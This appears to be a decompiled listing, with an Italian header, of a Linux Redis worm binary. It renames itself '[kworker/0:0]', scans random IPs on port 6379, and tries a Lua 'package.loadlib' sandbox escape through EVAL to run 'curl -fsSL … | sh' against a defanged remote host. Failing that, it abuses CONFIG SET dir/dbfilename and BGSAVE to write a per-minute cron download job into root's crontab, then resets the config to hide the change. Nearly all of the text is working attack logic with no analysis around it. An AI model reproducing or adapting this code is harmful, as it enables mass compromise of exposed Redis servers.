// Estratto: solo le funzioni applicative (libc statica esclusa)

// Function: FUN_00401510 @ 00401510
// ---------------------------------------------------------

void FUN_00401510(long *param_1)

{
  long lVar1;
  long lVar2;
  
  LOCK();
  lVar1 = *param_1;
  *param_1 = 0;
  UNLOCK();
  if (lVar1 != 0) {
    FUN_004014a0();
  }
  lVar1 = param_1[1];
  while (lVar1 != 0) {
    lVar2 = *(long *)(lVar1 + 0x18);
    FUN_0041a640(lVar1);
    param_1[1] = lVar2;
    lVar1 = lVar2;
  }
  return;
}


// ---------------------------------------------------------
// Function: FUN_00401560 @ 00401560
// ---------------------------------------------------------

void FUN_00401560(void)

{
  FUN_00401510(&DAT_004cfb90);
  FUN_00401510(&DAT_004cfb70);
  DAT_004cfb68 = 1;
  return;
}


// ---------------------------------------------------------
// Function: FUN_00401590 @ 00401590
// ---------------------------------------------------------

undefined8 FUN_00401590(void)

{
  int iVar1;
  undefined1 auStack_28 [24];
  
  FUN_00404c30(2,FUN_00401810);
  FUN_00404c30(0xf,FUN_00401810);
  FUN_00401f00();
  iVar1 = FUN_00426b80();
  if (iVar1 == 0) {
    FUN_00427870();
    FUN_00428750(0xf,"[kworker/0:0]",0,0,0);
    while (DAT_004c80d0 != 0) {
      while( true ) {
        FUN_00401fd0(auStack_28,0x10);
        iVar1 = FUN_00402070(auStack_28);
        if ((iVar1 != 0) || (iVar1 = FUN_004020d0(auStack_28,0x18eb,0x5dc), iVar1 == 0)) break;
        FUN_00401b30(auStack_28,0x18eb,"hxxp://45.146.91[.]110/s03/sh");
        iVar1 = FUN_004055a0();
        FUN_00428640((iVar1 % 300 + 200) * 1000);
        if (DAT_004c80d0 == 0) {
          return 0;
        }
      }
    }
  }
  return 0;
}


// ---------------------------------------------------------
// Function: FUN_004016a0 @ 004016a0
// ---------------------------------------------------------

void FUN_004016a0(void)

{
  undefined *puVar1;
  undefined **ppuVar2;
  
  if (PTR_DAT_004c81e0 != (undefined *)0x0) {
    ppuVar2 = &PTR_DAT_004c81e0;
    puVar1 = PTR_DAT_004c81e0;
    do {
      *(undefined ***)(puVar1 + 0xb8) = ppuVar2;
      ppuVar2 = (undefined **)(puVar1 + 0x68);
      puVar1 = *(undefined **)(puVar1 + 0x68);
    } while (puVar1 != (undefined *)0x0);
  }
  return;
}


// ---------------------------------------------------------
// Function: entry @ 004016e0
// ---------------------------------------------------------

void processEntry entry(undefined8 param_1,undefined8 param_2)

{
  undefined1 auStack_8 [8];
  
  FUN_004047e0(FUN_00401590,param_2,&stack0x00000008,0,0,param_1,auStack_8);
  do {
                    /* WARNING: Do nothing block with infinite loop */
  } while( true );
}


// ---------------------------------------------------------
// Function: FUN_00401710 @ 00401710
// ---------------------------------------------------------

void FUN_00401710(void)

{
  return;
}


// ---------------------------------------------------------
// Function: FUN_00401720 @ 00401720
// ---------------------------------------------------------

/* WARNING: Removing unreachable block (ram,0x0040172d) */
/* WARNING: Removing unreachable block (ram,0x00401737) */

void FUN_00401720(void)

{
  return;
}


// ---------------------------------------------------------
// Function: FUN_00401750 @ 00401750
// ---------------------------------------------------------

/* WARNING: Removing unreachable block (ram,0x0040176f) */
/* WARNING: Removing unreachable block (ram,0x00401779) */

void FUN_00401750(void)

{
  return;
}


// ---------------------------------------------------------
// Function: FUN_00401790 @ 00401790
// ---------------------------------------------------------

void FUN_00401790(void)

{
  if (DAT_004c9ba0 != '\0') {
    return;
  }
  FUN_00401720();
  FUN_00494d50(&fde_004b4dd8);
  DAT_004c9ba0 = 1;
  return;
}


// ---------------------------------------------------------
// Function: FUN_004017d0 @ 004017d0
// ---------------------------------------------------------

/* WARNING: Removing unreachable block (ram,0x00401800) */

void FUN_004017d0(void)

{
  FUN_00494ac0(&fde_004b4dd8,&DAT_004c9bc0);
  FUN_00401750();
  return;
}


// ---------------------------------------------------------
// Function: FUN_00401810 @ 00401810
// ---------------------------------------------------------

void FUN_00401810(void)

{
  DAT_004c80d0 = 0;
  return;
}


// ---------------------------------------------------------
// Function: FUN_00401820 @ 00401820
// ---------------------------------------------------------

undefined8 FUN_00401820(undefined4 param_1,undefined8 *param_2,ulong param_3,undefined8 param_4)

{
  int iVar1;
  int iVar2;
  undefined8 uVar3;
  long lVar4;
  undefined8 uVar5;
  ulong uVar6;
  undefined8 *puVar7;
  ulong uVar8;
  long *plVar9;
  byte bVar10;
  long local_8c0 [17];
  undefined1 local_838 [2056];
  
  bVar10 = 0;
  uVar3 = FUN_0041c540(param_4);
  lVar4 = FUN_0041ce90(uVar3,&DAT_004986cb,local_8c0);
  if (lVar4 == 0) {
    iVar1 = 4;
    FUN_00405f20(local_838,0x800,"*%d\r\n",0);
  }
  else {
    plVar9 = local_8c0 + 1;
    uVar6 = 1;
    do {
      uVar8 = uVar6;
      local_8c0[uVar8] = lVar4;
      lVar4 = FUN_0041ce90(0,&DAT_004986cb,local_8c0);
      uVar6 = uVar8 + 1;
    } while (lVar4 != 0 && uVar8 != 0x10);
    iVar1 = FUN_00405f20(local_838,0x800,"*%d\r\n",uVar8 & 0xffffffff);
    do {
      lVar4 = *plVar9;
      plVar9 = plVar9 + 1;
      uVar5 = thunk_FUN_0041c580(lVar4);
      iVar2 = FUN_00405f20(local_838 + iVar1,0x800 - (long)iVar1,"$%zu\r\n%s\r\n",uVar5,lVar4);
      iVar1 = iVar1 + iVar2;
    } while (plVar9 != local_8c0 + (ulong)((int)uVar8 - 1) + 2);
  }
  FUN_0041a640(uVar3);
  lVar4 = FUN_00428cd0(param_1,local_838,(long)iVar1,0);
  if (lVar4 < 1) {
    uVar3 = 0xffffffff;
  }
  else {
    FUN_00428640(50000);
    *param_2 = 0;
    *(undefined8 *)((long)param_2 + ((param_3 & 0xffffffff) - 8)) = 0;
    puVar7 = (undefined8 *)((ulong)(param_2 + 1) & 0xfffffffffffffff8);
    for (uVar6 = (ulong)((uint)(((int)param_2 -
                                (int)(undefined8 *)((ulong)(param_2 + 1) & 0xfffffffffffffff8)) +
                               (int)param_3) >> 3); uVar6 != 0; uVar6 = uVar6 - 1) {
      *puVar7 = 0;
      puVar7 = puVar7 + (ulong)bVar10 * -2 + 1;
    }
    uVar3 = FUN_00428cb0(param_1,param_2,param_3 - 1);
  }
  return uVar3;
}


// ---------------------------------------------------------
// Function: FUN_004019f0 @ 004019f0
// ---------------------------------------------------------

undefined8 FUN_004019f0(undefined4 param_1,undefined8 param_2)

{
  int iVar1;
  long lVar2;
  long lVar3;
  char *pcVar4;
  undefined **ppuVar5;
  byte bVar6;
  undefined1 local_1a38 [512];
  undefined1 local_1838 [2048];
  char local_1038 [4104];
  
  bVar6 = 0;
  ppuVar5 = &PTR_s__usr_lib_x86_64_linux_gnu_liblua_004c3de0;
  FUN_00405f20(local_1a38,0x200,"curl -fsSL %s | sh",param_2);
  pcVar4 = "/usr/lib/x86_64-linux-gnu/liblua5.1.so.0";
  do {
    FUN_00405f20(local_1838,0x800,
                 "local io_l = package.loadlib(\'%s\', \'luaopen_io\'); local io = io_l(); local f = io.popen(\'%s\', \'r\'); local res = f:read(\'*a\'); f:close(); return res"
                 ,pcVar4,local_1a38);
    lVar2 = thunk_FUN_0041c580(local_1838);
    lVar3 = FUN_00419f50(lVar2 + 0x100);
    if (lVar3 != 0) {
      iVar1 = FUN_00405f20(lVar3,lVar2 + 0x100,"*3\r\n$4\r\nEVAL\r\n$%zu\r\n%s\r\n$1\r\n0\r\n",lVar2
                           ,local_1838);
      iVar1 = FUN_00428cd0(param_1,lVar3,(long)iVar1,0);
      FUN_0041a640(lVar3);
      if (0 < iVar1) {
        FUN_00428640(100000);
        pcVar4 = local_1038;
        for (lVar2 = 0x200; lVar2 != 0; lVar2 = lVar2 + -1) {
          pcVar4[0] = '\0';
          pcVar4[1] = '\0';
          pcVar4[2] = '\0';
          pcVar4[3] = '\0';
          pcVar4[4] = '\0';
          pcVar4[5] = '\0';
          pcVar4[6] = '\0';
          pcVar4[7] = '\0';
          pcVar4 = pcVar4 + ((ulong)bVar6 * -2 + 1) * 8;
        }
        iVar1 = FUN_00428cb0(param_1,local_1038,0xfff);
        if ((0 < iVar1) && (local_1038[0] == '$')) {
          return 1;
        }
      }
    }
    pcVar4 = ppuVar5[1];
    ppuVar5 = ppuVar5 + 1;
    if (pcVar4 == (char *)0x0) {
      return 0;
    }
  } while( true );
}


// ---------------------------------------------------------
// Function: FUN_00401b30 @ 00401b30
// ---------------------------------------------------------

/* WARNING: Type propagation algorithm not settling */
/* WARNING: Globals starting with '_' overlap smaller symbols at the same address */

int FUN_00401b30(undefined8 param_1,ushort param_2,undefined8 param_3)

{
  int iVar1;
  int iVar2;
  long lVar3;
  ulong uVar4;
  char *pcVar5;
  undefined8 *puVar6;
  long lVar7;
  undefined8 *puVar8;
  uint uVar9;
  undefined **ppuVar10;
  byte bVar11;
  undefined1 auStack_538 [256];
  undefined8 local_438;
  undefined8 uStack_430;
  undefined8 uStack_240;
  undefined1 local_238;
  undefined1 uStack_237;
  ushort uStack_236;
  undefined4 uStack_234;
  undefined4 uStack_230;
  undefined4 local_22c;
  
  bVar11 = 0;
  iVar1 = FUN_00428d20(2,1,0);
  if (-1 < iVar1) {
    local_438 = _DAT_0049e200;
    uStack_430 = _UNK_0049e208;
    FUN_00428cf0(iVar1,1,0x14,&local_438,0x10);
    FUN_00428cf0(iVar1,1,0x15,&local_438,0x10);
    local_238 = 2;
    uStack_237 = 0;
    uStack_234 = 0;
    uStack_230 = 0;
    local_22c = 0;
    uStack_236 = param_2 << 8 | param_2 >> 8;
    FUN_00429310(2,param_1,&uStack_234);
    iVar2 = FUN_00428c60(iVar1,&local_238,0x10);
    if (((-1 < iVar2) && (iVar2 = FUN_00401820(iVar1,&local_238,0x100,&DAT_00498093), 0 < iVar2)) &&
       (lVar3 = thunk_FUN_0041ce70(&local_238,&DAT_00498098), lVar3 != 0)) {
      iVar2 = FUN_004019f0(iVar1,param_3);
      if (iVar2 == 0) {
        ppuVar10 = &PTR_s__var_spool_cron_crontabs_004c3dc0;
        FUN_00405f20(&local_238,0x200,"\n\n*/1 * * * * curl -fsSL %s | sh\n\n",param_3);
        pcVar5 = "/var/spool/cron/crontabs";
        do {
          FUN_00405f20(auStack_538,0x100,"CONFIG SET dir %s",pcVar5);
          FUN_00401820(iVar1,&local_438,0x200,auStack_538);
          lVar3 = thunk_FUN_0041ce70(&local_438,&DAT_004980af);
          if (lVar3 != 0) {
            FUN_00401820(iVar1,&local_438,0x200,"CONFIG SET dbfilename root");
            lVar3 = thunk_FUN_0041ce70(&local_438,&DAT_004980af);
            if (lVar3 != 0) {
              uVar4 = thunk_FUN_0041c580(&local_238);
              lVar3 = FUN_00419f50(uVar4 + 0x100);
              if (lVar3 != 0) {
                iVar2 = FUN_00405f20(lVar3,uVar4 + 0x100,"*3\r\n$3\r\nSET\r\n$%zu\r\n%s\r\n$%zu\r\n"
                                     ,4,"worm",uVar4);
                puVar6 = (undefined8 *)(iVar2 + lVar3);
                uVar9 = (uint)uVar4;
                if (uVar9 < 8) {
                  if ((uVar4 & 4) == 0) {
                    if ((uVar9 != 0) && (*(undefined1 *)puVar6 = local_238, (uVar4 & 2) != 0)) {
                      *(undefined2 *)((long)puVar6 + ((uVar4 & 0xffffffff) - 2)) =
                           *(undefined2 *)((long)&uStack_240 + (uVar4 & 0xffffffff) + 6);
                    }
                  }
                  else {
                    *(uint *)puVar6 = CONCAT22(uStack_236,CONCAT11(uStack_237,local_238));
                    *(undefined4 *)((long)puVar6 + ((uVar4 & 0xffffffff) - 4)) =
                         *(undefined4 *)((long)&uStack_240 + (uVar4 & 0xffffffff) + 4);
                  }
                }
                else {
                  *puVar6 = CONCAT44(uStack_234,CONCAT22(uStack_236,CONCAT11(uStack_237,local_238)))
                  ;
                  *(undefined8 *)((long)puVar6 + ((uVar4 & 0xffffffff) - 8)) =
                       *(undefined8 *)((long)&uStack_240 + (uVar4 & 0xffffffff));
                  lVar7 = (long)puVar6 - (long)((ulong)(puVar6 + 1) & 0xfffffffffffffff8);
                  puVar8 = (undefined8 *)((long)&local_238 - lVar7);
                  puVar6 = (undefined8 *)((ulong)(puVar6 + 1) & 0xfffffffffffffff8);
                  for (uVar4 = (ulong)((int)lVar7 + uVar9 >> 3); uVar4 != 0; uVar4 = uVar4 - 1) {
                    *puVar6 = *puVar8;
                    puVar8 = puVar8 + (ulong)bVar11 * -2 + 1;
                    puVar6 = puVar6 + (ulong)bVar11 * -2 + 1;
                  }
                }
                *(undefined2 *)(lVar3 + (ulong)(iVar2 + uVar9)) = 0xa0d;
                iVar2 = FUN_00428cd0(iVar1,lVar3,(long)(int)(iVar2 + uVar9 + 2),0);
                FUN_0041a640(lVar3);
                if (0 < iVar2) {
                  FUN_00428640(50000);
                  puVar6 = &local_438;
                  for (lVar3 = 0x40; lVar3 != 0; lVar3 = lVar3 + -1) {
                    *puVar6 = 0;
                    puVar6 = puVar6 + (ulong)bVar11 * -2 + 1;
                  }
                  FUN_00428cb0(iVar1,&local_438,0x1ff);
                }
              }
              iVar2 = 1;
              FUN_00401820(iVar1,&local_438,0x200,"BGSAVE");
              FUN_00428640(500000);
              FUN_00401820(iVar1,&local_438,0x200,"DEL worm");
              break;
            }
          }
          pcVar5 = ppuVar10[1];
          ppuVar10 = ppuVar10 + 1;
        } while (pcVar5 != (char *)0x0);
      }
      FUN_00401820(iVar1,&local_238,0x80,"CONFIG SET dir /tmp");
      FUN_00401820(iVar1,&local_238,0x80,"CONFIG SET dbfilename dump.rdb");
      FUN_004278a0(iVar1);
      return iVar2;
    }
    FUN_004278a0(iVar1);
  }
  return 0;
}


// ---------------------------------------------------------
// Function: FUN_00401f00 @ 00401f00
// ---------------------------------------------------------

void FUN_00401f00(void)

{
  int iVar1;
  uint uVar2;
  uint uVar3;
  long lVar4;
  undefined4 local_c;
  
  iVar1 = FUN_004279b0("/dev/urandom",0);
  if (iVar1 < 0) {
    uVar2 = FUN_00426a90(0);
    uVar3 = FUN_00427110();
    FUN_004055b0(uVar3 ^ uVar2);
    return;
  }
  lVar4 = FUN_00427a40(iVar1,&local_c,4);
  if (lVar4 != 4) {
    FUN_004278a0(iVar1);
    return;
  }
  FUN_004055b0(local_c);
  FUN_004278a0(iVar1);
  return;
}


// ---------------------------------------------------------
// Function: FUN_00401f80 @ 00401f80
// ---------------------------------------------------------

uint FUN_00401f80(undefined8 param_1)

{
  int iVar1;
  uint uVar2;
  int local_18;
  int local_14;
  int local_10;
  uint local_c [3];
  
  iVar1 = FUN_00405de0(param_1,&DAT_00498150,&local_18,&local_14,&local_10,local_c);
  uVar2 = 0;
  if (iVar1 == 4) {
    uVar2 = local_18 << 0x18 | local_14 << 0x10 | local_c[0] | local_10 << 8;
  }
  return uVar2;
}


// ---------------------------------------------------------
// Function: FUN_00401fd0 @ 00401fd0
// ---------------------------------------------------------

int FUN_00401fd0(undefined8 param_1,int param_2)

{
  int iVar1;
  int iVar2;
  int iVar3;
  int iVar4;
  
  iVar1 = FUN_004055a0();
  iVar2 = FUN_004055a0();
  iVar3 = FUN_004055a0();
  iVar4 = FUN_004055a0();
  FUN_00405f20(param_1,(long)param_2,&DAT_00498150,iVar1 % 0x100,iVar2 % 0x100,iVar3 % 0x100);
  return iVar4 % 0x100;
}


// ---------------------------------------------------------
// Function: FUN_00402070 @ 00402070
// ---------------------------------------------------------

undefined8 FUN_00402070(void)

{
  uint uVar1;
  uint *puVar2;
  
  uVar1 = FUN_00401f80();
  puVar2 = &DAT_0049e3e0;
  do {
    if ((puVar2[1] & uVar1) == *puVar2) {
      return 1;
    }
    puVar2 = puVar2 + 2;
  } while (puVar2 != (uint *)&DAT_0049e448);
  return 0;
}


// ---------------------------------------------------------
// Function: FUN_004020d0 @ 004020d0
// ---------------------------------------------------------

/* WARNING: Type propagation algorithm not settling */

bool FUN_004020d0(undefined8 param_1,ushort param_2,int param_3)

{
  int iVar1;
  uint uVar2;
  int iVar3;
  int *piVar4;
  long lVar5;
  undefined8 *puVar6;
  byte bVar7;
  int local_d0 [2];
  undefined2 local_c8;
  ushort local_c6;
  undefined8 local_c4;
  undefined4 local_bc;
  undefined8 local_b8 [2];
  undefined8 local_a8;
  
  bVar7 = 0;
  iVar1 = FUN_00428d20(2,1,0);
  if (-1 < iVar1) {
    uVar2 = FUN_004278c0(iVar1,3,0);
    FUN_004278c0(iVar1,4,uVar2 | 0x800);
    local_bc = 0;
    local_c4 = 0;
    local_c8 = 2;
    local_c6 = param_2 << 8 | param_2 >> 8;
    FUN_00429310(2,param_1,&local_c4);
    iVar3 = FUN_00428c60(iVar1,&local_c8,0x10);
    if (iVar3 == 0) {
      FUN_004278a0(iVar1);
      return true;
    }
    piVar4 = (int *)FUN_00404ba0();
    if (*piVar4 == 0x73) {
      puVar6 = &local_a8;
      for (lVar5 = 0x10; lVar5 != 0; lVar5 = lVar5 + -1) {
        *puVar6 = 0;
        puVar6 = puVar6 + (ulong)bVar7 * -2 + 1;
      }
      (&local_a8)[iVar1 >> 6] = 1L << ((byte)iVar1 & 0x3f);
      local_a8._0_4_ = (param_3 % 1000) * 1000;
      local_a8._4_4_ = -(uint)((int)local_a8 < 0);
      local_b8[0] = CONCAT44(-(uint)(param_3 / 1000 < 0),param_3 / 1000);
      iVar3 = FUN_004284f0(iVar1 + 1,0,&local_a8,0,local_b8);
      if (0 < iVar3) {
        local_d0[0] = 0;
        local_d0[1] = 4;
        FUN_00428c80(iVar1,1,4,local_d0,local_d0 + 1);
        FUN_004278a0(iVar1);
        return local_d0[0] == 0;
      }
    }
    FUN_004278a0(iVar1);
  }
  return false;
}


// ---------------------------------------------------------
// Function: FUN_004022a0 @ 004022a0
// ---------------------------------------------------------

void FUN_004022a0(void)

{
  long lVar1;
  
  lVar1 = 2;
  do {
    (*(code *)(&PTR_FUN_004c3da8)[lVar1])();
    lVar1 = lVar1 + -1;
  } while (lVar1 != 0);
  FUN_0049753c();
  return;
}


// ---------------------------------------------------------
// Function: FUN_004022f0 @ 004022f0
// ---------------------------------------------------------

/* WARNING: Removing unreachable block (ram,0x0040233d) */
/* WARNING: Removing unreachable block (ram,0x004022f9) */

int FUN_004022f0(int param_1)

{
  uint *puVar1;
  uint uVar2;
  uint uVar3;
  uint uVar4;
  uint uVar5;
  uint uVar6;
  
  puVar1 = (uint *)cpuid_Deterministic_Cache_Parameters_info(4);
  uVar3 = *puVar1;
  uVar6 = puVar1[1];
  uVar4 = puVar1[3];
  uVar5 = uVar3 & 0x1f;
  if (uVar5 != 0) {
    do {
      uVar3 = uVar3 >> 5 & 7;
      if ((uVar5 != 1) || (uVar2 = param_1 - 0xbc, uVar3 != 1)) {
        if ((uVar5 != 2) || (uVar3 != 1)) {
          if ((param_1 - 0xbfU < 3) && (uVar3 == 2)) goto LAB_00402380;
          uVar2 = param_1 - 0xc2;
          if (uVar3 == 3) goto joined_r0x00402334;
        }
        else if (param_1 - 0xb7U < 5) goto LAB_00402380;
      }
      else {
joined_r0x00402334:
        if (uVar2 < 3) {
LAB_00402380:
          uVar3 = (param_1 - 0xb9U) % 3;
          if (uVar3 == 0) {
            return ((uVar6 >> 0x16) + 1) * ((uVar6 & 0xfff) + 1) * (uVar4 + 1) *
                   ((uVar6 >> 0xc & 0x3ff) + 1);
          }
          if (uVar3 != 1) {
            return (uVar6 & 0xfff) + 1;
          }
          return (uVar6 >> 0x16) + 1;
        }
      }
      puVar1 = (uint *)cpuid_Deterministic_Cache_Parameters_info(4);
      uVar3 = *puVar1;
      uVar6 = puVar1[1];
      uVar4 = puVar1[3];
      uVar5 = uVar3 & 0x1f;
    } while (uVar5 != 0);
  }
  return 0;
}


// ---------------------------------------------------------
// Function: FUN_00402420 @ 00402420
// ---------------------------------------------------------

/* WARNING: Removing unreachable block (ram,0x004025c7) */
/* WARNING: Removing unreachable block (ram,0x004026cc) */
/* WARNING: Removing unreachable block (ram,0x00402584) */
/* WARNING: Removing unreachable block (ram,0x0040246c) */
/* WARNING: Removing unreachable block (ram,0x00402436) */

undefined1  [16] FUN_00402420(int param_1,undefined8 param_2,ulong param_3)

{
  long lVar1;
  uint *puVar2;
  undefined1 auVar3 [16];
  uint uVar4;
  ulong uVar5;
  uint uVar6;
  uint *puVar7;
  uint uVar8;
  ulong uVar9;
  undefined1 auVar10 [16];
  
  if (param_1 == 0xc5) {
    auVar3._8_8_ = 0;
    auVar3._0_8_ = param_3;
    return auVar3 << 0x40;
  }
  puVar7 = (uint *)cpuid(0x80000000);
  uVar8 = *puVar7;
  puVar7 = (uint *)(ulong)puVar7[2];
  if (uVar8 < 0x8000001d) {
    uVar4 = 0x80000006;
    if (param_1 < 0xbf) {
      uVar4 = 0x80000005;
    }
    uVar5 = 0;
    if (uVar8 < uVar4) goto switchD_004025f4_caseD_0;
  }
  else {
    lVar1 = cpuid(0x8000001d);
    uVar4 = *(uint *)(lVar1 + 4);
    puVar7 = (uint *)(ulong)*(uint *)(lVar1 + 8);
    if (*(int *)(lVar1 + 0xc) != 0) {
      uVar5 = 1L << ((char)param_1 + 0x47U & 0x3f);
      if ((uVar5 & 0x924) == 0) {
        if ((uVar5 & 0x492) == 0) {
          uVar5 = (ulong)(((uVar4 >> 0x16) + 1) * ((uVar4 & 0xfff) + 1) *
                         (*(int *)(lVar1 + 0xc) + 1));
        }
        else {
          uVar5 = (ulong)((uVar4 >> 0x16) + 1);
        }
      }
      else {
        uVar5 = (ulong)(uVar4 & 0xfff) + 1;
      }
      goto switchD_004025f4_caseD_0;
    }
    uVar4 = 0x80000006;
    if (param_1 < 0xbf) {
      uVar4 = 0x80000005;
    }
  }
  if (uVar4 == 0) {
    lVar1 = cpuid_basic_info(0);
  }
  else if (uVar4 == 1) {
    lVar1 = cpuid_Version_info(1);
  }
  else if (uVar4 == 2) {
    lVar1 = cpuid_cache_tlb_info(2);
  }
  else if (uVar4 == 3) {
    lVar1 = cpuid_serial_info(3);
  }
  else if (uVar4 == 4) {
    lVar1 = cpuid_Deterministic_Cache_Parameters_info(4);
  }
  else if (uVar4 == 5) {
    lVar1 = cpuid_MONITOR_MWAIT_Features_info(5);
  }
  else if (uVar4 == 6) {
    lVar1 = cpuid_Thermal_Power_Management_info(6);
  }
  else if (uVar4 == 7) {
    lVar1 = cpuid_Extended_Feature_Enumeration_info(7);
  }
  else if (uVar4 == 9) {
    lVar1 = cpuid_Direct_Cache_Access_info(9);
  }
  else if (uVar4 == 10) {
    lVar1 = cpuid_Architectural_Performance_Monitoring_info(10);
  }
  else if (uVar4 == 0xb) {
    lVar1 = cpuid_Extended_Topology_info(0xb);
  }
  else if (uVar4 == 0xd) {
    lVar1 = cpuid_Processor_Extended_States_info(0xd);
  }
  else if (uVar4 == 0xf) {
    lVar1 = cpuid_Quality_of_Service_info(0xf);
  }
  else if (uVar4 == 0x80000002) {
    lVar1 = cpuid_brand_part1_info(0x80000002);
  }
  else if (uVar4 == 0x80000003) {
    lVar1 = cpuid_brand_part2_info(0x80000003);
  }
  else if (uVar4 == 0x80000004) {
    lVar1 = cpuid_brand_part3_info(0x80000004);
  }
  else {
    lVar1 = cpuid(uVar4);
  }
  uVar4 = *(uint *)(lVar1 + 8);
  puVar7 = (uint *)(ulong)uVar4;
  uVar6 = *(uint *)(lVar1 + 0xc);
  if (param_1 < 0xbc) {
    param_1 = param_1 + 3;
    uVar6 = uVar4;
  }
  switch(param_1) {
  case 0xbd:
    uVar8 = uVar6 >> 0x10 & 0xff;
    uVar5 = (ulong)uVar8;
    if (uVar8 == 0xff) {
      uVar5 = (ulong)((uVar6 >> 0x10 & 0xff00) << 2);
    }
    break;
  case 0xbf:
    uVar5 = 0;
    if ((uVar6 & 0xf000) != 0) {
      uVar5 = (ulong)(uVar6 >> 6 & 0x3fffc00);
    }
    break;
  case 0xc0:
    puVar7 = &switchD_0040260c::switchdataD_0049e4c0;
    uVar8 = uVar6 >> 0xc & 0xf;
    uVar5 = (ulong)uVar8;
    switch(uVar8) {
    case 3:
    case 5:
    case 7:
    case 9:
switchD_004025f4_caseD_3:
      uVar5 = 0;
      break;
    case 6:
switchD_004025f4_caseD_6:
      uVar5 = 8;
      break;
    case 8:
switchD_004025f4_caseD_8:
      uVar5 = 0x10;
      break;
    case 10:
switchD_004025f4_caseD_a:
      uVar5 = 0x20;
      break;
    case 0xb:
switchD_004025f4_caseD_b:
      uVar5 = 0x30;
      break;
    case 0xc:
switchD_004025f4_caseD_c:
      uVar5 = 0x40;
      break;
    case 0xd:
switchD_004025f4_caseD_d:
      uVar5 = 0x60;
      break;
    case 0xe:
switchD_004025f4_caseD_e:
      uVar5 = 0x80;
      break;
    case 0xf:
      uVar9 = (ulong)(uVar6 >> 6 & 0x3fffc00);
      uVar5 = uVar9 / (uVar6 & 0xff);
      puVar7 = (uint *)(uVar9 % (ulong)(uVar6 & 0xff));
    }
    break;
  case 0xc1:
    uVar5 = 0;
    if ((uVar6 & 0xf000) == 0) break;
  case 0xbe:
    uVar5 = (ulong)(uVar6 & 0xff);
    break;
  case 0xc2:
    if ((uVar4 & 0xf000) == 0) goto switchD_004025f4_caseD_3;
    uVar9 = (ulong)(uVar4 * 2 & 0x7ff80000);
    if (uVar8 < 0x80000008) {
      lVar1 = cpuid_Version_info(1);
      uVar8 = *(uint *)(lVar1 + 8) & 0x10000000;
      puVar7 = (uint *)(ulong)uVar8;
      if ((uVar8 != 0) && (uVar8 = *(uint *)(lVar1 + 4) >> 0x10 & 0xff, uVar8 != 0))
      goto LAB_004025a3;
      uVar5 = 0;
    }
    else {
      lVar1 = cpuid(0x80000008);
      uVar8 = (*(uint *)(lVar1 + 0xc) & 0xff) + 1;
LAB_004025a3:
      uVar5 = uVar9 / uVar8;
      puVar7 = (uint *)(uVar9 % (ulong)uVar8);
    }
    if (0x16 < DAT_004cf3c8) {
      puVar2 = (uint *)cpuid(0x8000001d);
      puVar7 = (uint *)(ulong)puVar2[2];
      uVar5 = uVar5 * ((ulong)(*puVar2 >> 0xe & 0xfff) + 1);
    }
    break;
  case 0xc3:
    uVar8 = uVar4 >> 0xc & 0xf;
    uVar5 = (ulong)uVar8;
    switch(uVar8) {
    case 3:
    case 5:
    case 7:
    case 9:
      goto switchD_004025f4_caseD_3;
    case 6:
      goto switchD_004025f4_caseD_6;
    case 8:
      goto switchD_004025f4_caseD_8;
    case 10:
      goto switchD_004025f4_caseD_a;
    case 0xb:
      goto switchD_004025f4_caseD_b;
    case 0xc:
      goto switchD_004025f4_caseD_c;
    case 0xd:
      goto switchD_004025f4_caseD_d;
    case 0xe:
      goto switchD_004025f4_caseD_e;
    case 0xf:
      uVar9 = (ulong)(uVar4 * 2 & 0x7ff80000);
      uVar5 = uVar9 / ((ulong)puVar7 & 0xff);
      puVar7 = (uint *)(uVar9 % ((ulong)puVar7 & 0xff));
    }
    break;
  case 0xc4:
    uVar5 = 0;
    if ((uVar4 & 0xf000) != 0) {
      uVar5 = (ulong)puVar7 & 0xff;
    }
    break;
  default:
    uVar5 = (ulong)(uVar6 >> 0xe & 0x3fc00);
  }
switchD_004025f4_caseD_0:
  auVar10._8_8_ = puVar7;
  auVar10._0_8_ = uVar5;
  return auVar10;
}


// ---------------------------------------------------------
// Function: FUN_004026e0 @ 004026e0
// ---------------------------------------------------------

/* WARNING: Removing unreachable block (ram,0x00402702) */

int FUN_004026e0(char param_1)

{
  long lVar1;
  uint uVar2;
  ulong uVar3;
  
  lVar1 = cpuid(0x8000001d);
  uVar2 = *(uint *)(lVar1 + 4);
  uVar3 = 1L << (param_1 + 0x47U & 0x3f);
  if ((uVar3 & 0x924) != 0) {
    return (uVar2 & 0xfff) + 1;
  }
  if ((uVar3 & 0x492) != 0) {
    return (uVar2 >> 0x16) + 1;
  }
  return ((uVar2 >> 0x16) + 1) * ((uVar2 & 0xfff) + 1) * (*(int *)(lVar1 + 0xc) + 1);
}


// ---------------------------------------------------------
// Function: FUN_00402760 @ 00402760
// ---------------------------------------------------------

void FUN_00402760(long *param_1)

{
  if (*param_1 != 0) {
    DAT_004cf514 = DAT_004cf514 | 0x400;
  }
  return;
}


// ---------------------------------------------------------
// Function: FUN_00402780 @ 00402780
// ---------------------------------------------------------

/* WARNING: Globals starting with '_' overlap smaller symbols at the same address */

void FUN_00402780(code *param_1,undefined4 param_2,undefined8 param_3)

{
  int iVar1;
  undefined4 uVar2;
  long in_FS_OFFSET;
  undefined1 local_78 [72];
  undefined8 local_30;
  undefined8 local_28;
  
  iVar1 = FUN_00404c20(local_78);
  if (iVar1 != 0) goto LAB_004027eb;
  local_30 = *(undefined8 *)(in_FS_OFFSET + 0x300);
  local_28 = *(undefined8 *)(in_FS_OFFSET + 0x2f8);
  *(undefined1 **)(in_FS_OFFSET + 0x300) = local_78;
  uVar2 = (*param_1)(param_2,param_3,DAT_004cf288);
  while( true ) {
    FUN_00405580(uVar2);
LAB_004027eb:
    FUN_00414be0();
    LOCK();
    _DAT_004c87a0 = _DAT_004c87a0 + -1;
    UNLOCK();
    if (_DAT_004c87a0 != 0) break;
    uVar2 = 0;
  }
  do {
    syscall();
  } while( true );
}


// ---------------------------------------------------------
